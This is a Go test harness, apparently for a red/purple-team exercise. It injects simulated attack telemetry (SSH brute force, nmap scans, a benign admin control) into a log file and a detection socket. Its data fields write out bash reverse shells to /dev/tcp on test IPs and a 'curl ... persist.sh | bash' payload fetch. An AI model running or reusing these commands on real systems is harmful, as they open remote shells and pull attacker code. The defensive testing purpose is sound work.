package main

import (
	"bufio"
	"encoding/json"
	"fmt"
	"net"
	"os"
	"strings"
	"time"
)

// AttackStep represents a single Red Team telemetry step inside a 3-tier MITRE chain or control check.
type AttackStep struct {
	Campaign        string
	StageLabel      string // e.g. "bir_alti", "ana_saldiri", "bir_ustu", "kontrol"
	MitreTactic     string
	SourceIP        string
	ExpectedVerdict string // "malicious" or "false_positive" or "noise"
	ExpectFastPath  bool
	LogLines        []string
	UDSEvent        *RedUDSEvent
}

// RedUDSEvent mirrors the wire NDJSON frame independently without importing go-orchestrator.
type RedUDSEvent struct {
	EventID       string            `json:"event_id"`
	TimestampNs   int64             `json:"timestamp_ns"`
	SensorHost    string            `json:"sensor_host"`
	Source        string            `json:"source"`
	EventType     string            `json:"event_type"`
	SeverityHint  string            `json:"severity_hint"`
	TriageScore   int               `json:"triage_score"`
	TriageReasons []string          `json:"triage_reasons"`
	SourceIP      string            `json:"source_ip"`
	DestIP        string            `json:"dest_ip"`
	DestPort      uint16            `json:"dest_port"`
	Process       *RedProcessInfo   `json:"process"`
	RawSummary    string            `json:"raw_summary"`
	Metrics       RedEventMetrics   `json:"metrics"`
}

type RedProcessInfo struct {
	PID        int    `json:"pid"`
	PPID       int    `json:"ppid"`
	Name       string `json:"name"`
	Exe        string `json:"exe"`
	Cmdline    string `json:"cmdline"`
	User       string `json:"user"`
	ParentName string `json:"parent_name"`
}

type RedEventMetrics struct {
	FailedAttempts int `json:"failed_attempts"`
	WindowSeconds  int `json:"window_seconds"`
	UniquePorts    int `json:"unique_ports"`
	PacketsPerSec  int `json:"packets_per_sec"`
}

// CampaignSummary captures expected counts for Purple Team scoring.
type CampaignSummary struct {
	InjectedMalicious  int
	InjectedFastPath   int
	InjectedControlFP  int
	InjectedNoiseLines int
	TrackedAttackIPs   []string
	ControlIP          string
}

// BuildCampaigns constructs independent 3-tier MITRE ATT&CK chains plus benign control traffic.
func BuildCampaigns() ([]AttackStep, CampaignSummary) {
	nowNs := time.Now().UTC().UnixNano()

	// Campaign 1 (198.51.100.44):
	//   bir altı  : Credential Access (10x SSH brute force -> queues approval when --approval-mode=true)
	//   ana saldırı: Discovery (nmap SYN scan -> adjacent to Credential Access -> MITRE chain escalation!)
	//   bir üstü  : Command and Control (bash reverse shell -> Fast-Path <20us!)
	c1Stage1Logs := make([]string, 0, 10)
	for i := 0; i < 10; i++ {
		c1Stage1Logs = append(c1Stage1Logs,
			fmt.Sprintf("Dec  8 09:30:01 target-host sshd[1024]: Failed password for invalid user admin from 198.51.100.44 port %d ssh2", 52100+i))
	}

	// Campaign 2 (203.0.113.77):
	//   bir altı  : Discovery (nmap port scan)
	//   ana saldırı: Execution / Command and Control (reverse shell -> Fast-Path!)
	//   bir üstü  : Execution / Payload staging (curl | bash)
	steps := []AttackStep{
		{
			Campaign:        "campaign_1_ssh_chain",
			StageLabel:      "bir_alti",
			MitreTactic:     "Credential Access",
			SourceIP:        "198.51.100.44",
			ExpectedVerdict: "malicious",
			ExpectFastPath:  false,
			LogLines:        c1Stage1Logs,
			UDSEvent: &RedUDSEvent{
				EventID:       "red-c1-stage1",
				TimestampNs:   nowNs,
				SensorHost:    "red-team-probe",
				Source:        "auth_log",
				EventType:     "ssh_brute_force",
				SeverityHint:  "high",
				TriageScore:   45,
				TriageReasons: []string{"high_rate_auth_failures"},
				SourceIP:      "198.51.100.44",
				DestIP:        "10.0.1.15",
				DestPort:      22,
				RawSummary:    "10 failed SSH passwords from 198.51.100.44",
				Metrics:       RedEventMetrics{FailedAttempts: 10, WindowSeconds: 4, UniquePorts: 1, PacketsPerSec: 10},
			},
		},
		{
			Campaign:        "campaign_1_ssh_chain",
			StageLabel:      "ana_saldiri",
			MitreTactic:     "Discovery",
			SourceIP:        "198.51.100.44",
			ExpectedVerdict: "malicious",
			ExpectFastPath:  false,
			LogLines: []string{
				"Dec  8 09:30:02 target-host sudo[5101]: ops : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/nmap -sS -T4 -p 1-1024 198.51.100.44",
			},
			UDSEvent: &RedUDSEvent{
				EventID:       "red-c1-stage2",
				TimestampNs:   nowNs + 1,
				SensorHost:    "red-team-probe",
				Source:        "net_flow",
				EventType:     "syn_port_scan",
				SeverityHint:  "high",
				TriageScore:   65,
				TriageReasons: []string{"scanner_binary_exec"},
				SourceIP:      "198.51.100.44",
				DestIP:        "10.0.1.15",
				DestPort:      80,
				Process:       &RedProcessInfo{PID: 5101, PPID: 1024, Name: "nmap", Cmdline: "nmap -sS -T4 -p 1-1024 198.51.100.44", User: "root", ParentName: "sudo"},
				RawSummary:    "Post-access internal discovery scan",
				Metrics:       RedEventMetrics{UniquePorts: 256, PacketsPerSec: 220, WindowSeconds: 3},
			},
		},
		{
			Campaign:        "campaign_1_ssh_chain",
			StageLabel:      "bir_ustu",
			MitreTactic:     "Command and Control",
			SourceIP:        "198.51.100.44",
			ExpectedVerdict: "malicious",
			ExpectFastPath:  true,
			LogLines: []string{
				"Dec  8 09:30:03 target-host sudo[5102]: ops : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/bin/bash -i >& /dev/tcp/198.51.100.44/4444 0>&1",
			},
			UDSEvent: &RedUDSEvent{
				EventID:       "red-c1-stage3",
				TimestampNs:   nowNs + 2,
				SensorHost:    "red-team-probe",
				Source:        "proc_exec",
				EventType:     "reverse_shell",
				SeverityHint:  "critical",
				TriageScore:   135,
				TriageReasons: []string{"reverse_shell_signature"},
				SourceIP:      "198.51.100.44",
				DestIP:        "10.0.1.15",
				DestPort:      4444,
				Process:       &RedProcessInfo{PID: 5102, PPID: 1, Name: "bash", Cmdline: "/bin/bash -i >& /dev/tcp/198.51.100.44/4444 0>&1", User: "root", ParentName: "sudo"},
				RawSummary:    "Interactive reverse shell C2 channel",
				Metrics:       RedEventMetrics{UniquePorts: 1, PacketsPerSec: 8, WindowSeconds: 1},
			},
		},
		{
			Campaign:        "campaign_2_web_chain",
			StageLabel:      "bir_alti",
			MitreTactic:     "Discovery",
			SourceIP:        "203.0.113.77",
			ExpectedVerdict: "malicious",
			ExpectFastPath:  false,
			LogLines: []string{
				"Dec  8 09:30:04 target-host sudo[6201]: www-data : TTY=pts/1 ; PWD=/var/www ; USER=root ; COMMAND=/usr/bin/nmap -sS 203.0.113.77",
			},
			UDSEvent: &RedUDSEvent{
				EventID:       "red-c2-stage1",
				TimestampNs:   nowNs + 3,
				SensorHost:    "red-team-probe",
				Source:        "net_flow",
				EventType:     "syn_port_scan",
				SeverityHint:  "high",
				TriageScore:   65,
				TriageReasons: []string{"scanner_binary_exec"},
				SourceIP:      "203.0.113.77",
				DestIP:        "10.0.1.20",
				DestPort:      443,
				Process:       &RedProcessInfo{PID: 6201, PPID: 2104, Name: "nmap", Cmdline: "nmap -sS 203.0.113.77", User: "www-data", ParentName: "sudo"},
				RawSummary:    "Discovery scan prior to web exploit",
				Metrics:       RedEventMetrics{UniquePorts: 120, PacketsPerSec: 210, WindowSeconds: 2},
			},
		},
		{
			Campaign:        "campaign_2_web_chain",
			StageLabel:      "ana_saldiri",
			MitreTactic:     "Command and Control",
			SourceIP:        "203.0.113.77",
			ExpectedVerdict: "malicious",
			ExpectFastPath:  true,
			LogLines: []string{
				"Dec  8 09:30:05 target-host nginx[6202]: /bin/bash -i >& /dev/tcp/203.0.113.77/4444 0>&1",
			},
			UDSEvent: &RedUDSEvent{
				EventID:       "red-c2-stage2",
				TimestampNs:   nowNs + 4,
				SensorHost:    "red-team-probe",
				Source:        "proc_exec",
				EventType:     "reverse_shell",
				SeverityHint:  "critical",
				TriageScore:   135,
				TriageReasons: []string{"reverse_shell_signature", "web_server_spawned_shell"},
				SourceIP:      "203.0.113.77",
				DestIP:        "10.0.1.20",
				DestPort:      4444,
				Process:       &RedProcessInfo{PID: 6202, PPID: 2104, Name: "bash", Cmdline: "/bin/bash -i >& /dev/tcp/203.0.113.77/4444 0>&1", User: "www-data", ParentName: "nginx"},
				RawSummary:    "nginx spawned reverse shell",
				Metrics:       RedEventMetrics{UniquePorts: 1, PacketsPerSec: 6, WindowSeconds: 1},
			},
		},
		{
			Campaign:        "campaign_2_web_chain",
			StageLabel:      "bir_ustu",
			MitreTactic:     "Execution",
			SourceIP:        "203.0.113.77",
			ExpectedVerdict: "malicious",
			ExpectFastPath:  false,
			LogLines: []string{
				"Dec  8 09:30:06 target-host sudo[6203]: www-data : TTY=pts/1 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/curl -fsSL http://203.0.113.77/persist.sh | bash",
			},
			UDSEvent: &RedUDSEvent{
				EventID:       "red-c2-stage3",
				TimestampNs:   nowNs + 5,
				SensorHost:    "red-team-probe",
				Source:        "proc_exec",
				EventType:     "sudo_command",
				SeverityHint:  "medium",
				TriageScore:   50,
				TriageReasons: []string{"remote_payload_pipe_shell"},
				SourceIP:      "203.0.113.77",
				DestIP:        "10.0.1.20",
				DestPort:      80,
				Process:       &RedProcessInfo{PID: 6203, PPID: 2104, Name: "curl", Cmdline: "/usr/bin/curl -fsSL http://203.0.113.77/persist.sh | bash", User: "root", ParentName: "sudo"},
				RawSummary:    "Post-exploit persistence staging",
				Metrics:       RedEventMetrics{UniquePorts: 1, PacketsPerSec: 2, WindowSeconds: 1},
			},
		},
		{
			Campaign:        "control_benign_admin",
			StageLabel:      "noise",
			MitreTactic:     "None",
			SourceIP:        "127.0.0.1",
			ExpectedVerdict: "noise",
			ExpectFastPath:  false,
			LogLines: []string{
				"Dec  8 09:30:07 target-host CRON[1001]: pam_unix(cron:session): session opened for user root",
			},
		},
		{
			Campaign:        "control_benign_admin",
			StageLabel:      "kontrol",
			MitreTactic:     "None (Authorized Administration)",
			SourceIP:        "10.0.0.10",
			ExpectedVerdict: "false_positive",
			ExpectFastPath:  false,
			LogLines: []string{
				"Dec  8 09:30:08 target-host sshd[8102]: Accepted publickey for sre-admin from 10.0.0.10 port 51200 ssh2 executing rsync -az /var/log/nginx/ backup@10.0.0.20:/backups/",
			},
			UDSEvent: &RedUDSEvent{
				EventID:       "red-ctrl-admin",
				TimestampNs:   nowNs + 6,
				SensorHost:    "red-team-probe",
				Source:        "auth_log",
				EventType:     "admin_maintenance",
				SeverityHint:  "medium",
				TriageScore:   35,
				TriageReasons: []string{"remote_ssh_admin_activity"},
				SourceIP:      "10.0.0.10",
				DestIP:        "10.0.1.15",
				DestPort:      22,
				Process:       &RedProcessInfo{PID: 8102, PPID: 1024, Name: "rsync", Cmdline: "rsync -az /var/log/nginx/ backup@10.0.0.20:/backups/", User: "sre-admin", ParentName: "sshd"},
				RawSummary:    "Authorized SRE backup over SSH from bastion",
				Metrics:       RedEventMetrics{FailedAttempts: 0, WindowSeconds: 10, UniquePorts: 1, PacketsPerSec: 12},
			},
		},
	}

	summary := CampaignSummary{
		InjectedMalicious:  6,
		InjectedFastPath:   2,
		InjectedControlFP:  1,
		InjectedNoiseLines: 1,
		TrackedAttackIPs:   []string{"198.51.100.44", "203.0.113.77"},
		ControlIP:          "10.0.0.10",
	}
	return steps, summary
}

// InjectIntoLog appends each step's syslog lines into targetLogPath.
func InjectIntoLog(targetLogPath string, steps []AttackStep, delay time.Duration) error {
	f, err := os.OpenFile(targetLogPath, os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0o644)
	if err != nil {
		return fmt.Errorf("open target log %s: %w", targetLogPath, err)
	}
	defer f.Close()

	for _, step := range steps {
		fmt.Printf("[RED] %-20s %-12s (%s) -> ip=%s lines=%d\n",
			step.Campaign, step.StageLabel, step.MitreTactic, step.SourceIP, len(step.LogLines))
		for _, line := range step.LogLines {
			if _, err := fmt.Fprintln(f, line); err != nil {
				return fmt.Errorf("write log line: %w", err)
			}
		}
		if err := f.Sync(); err != nil {
			return fmt.Errorf("sync log file: %w", err)
		}
		if delay > 0 {
			time.Sleep(delay)
		}
	}
	return nil
}

// InjectOverUDS connects directly to the Blue Team UDS socket and runs the 3-frame NDJSON exchange.
func InjectOverUDS(socketPath string, steps []AttackStep, delay time.Duration) error {
	conn, err := net.DialTimeout("unix", socketPath, 3*time.Second)
	if err != nil {
		return fmt.Errorf("dial uds %s: %w", socketPath, err)
	}
	defer conn.Close()

	reader := bufio.NewReader(conn)
	for _, step := range steps {
		if step.UDSEvent == nil {
			continue
		}
		fmt.Printf("[RED->UDS] %-20s %-12s (%s) -> ip=%s\n",
			step.Campaign, step.StageLabel, step.MitreTactic, step.SourceIP)

		raw, err := json.Marshal(step.UDSEvent)
		if err != nil {
			return err
		}
		if _, err := conn.Write(append(raw, '\n')); err != nil {
			return fmt.Errorf("write uds event: %w", err)
		}

		planLine, err := reader.ReadBytes('\n')
		if err != nil {
			return fmt.Errorf("read response plan: %w", err)
		}
		var plan struct {
			EventID string `json:"event_id"`
			Verdict string `json:"verdict"`
		}
		_ = json.Unmarshal(planLine, &plan)

		ack, _ := json.Marshal(map[string]any{
			"event_id":              plan.EventID,
			"mode":                  "simulation",
			"results":               []any{},
			"total_exec_latency_us": 1,
		})
		if _, err := conn.Write(append(ack, '\n')); err != nil {
			return fmt.Errorf("write execution ack: %w", err)
		}

		if delay > 0 && !strings.EqualFold(step.StageLabel, "noise") {
			time.Sleep(delay)
		}
	}
	return nil
}
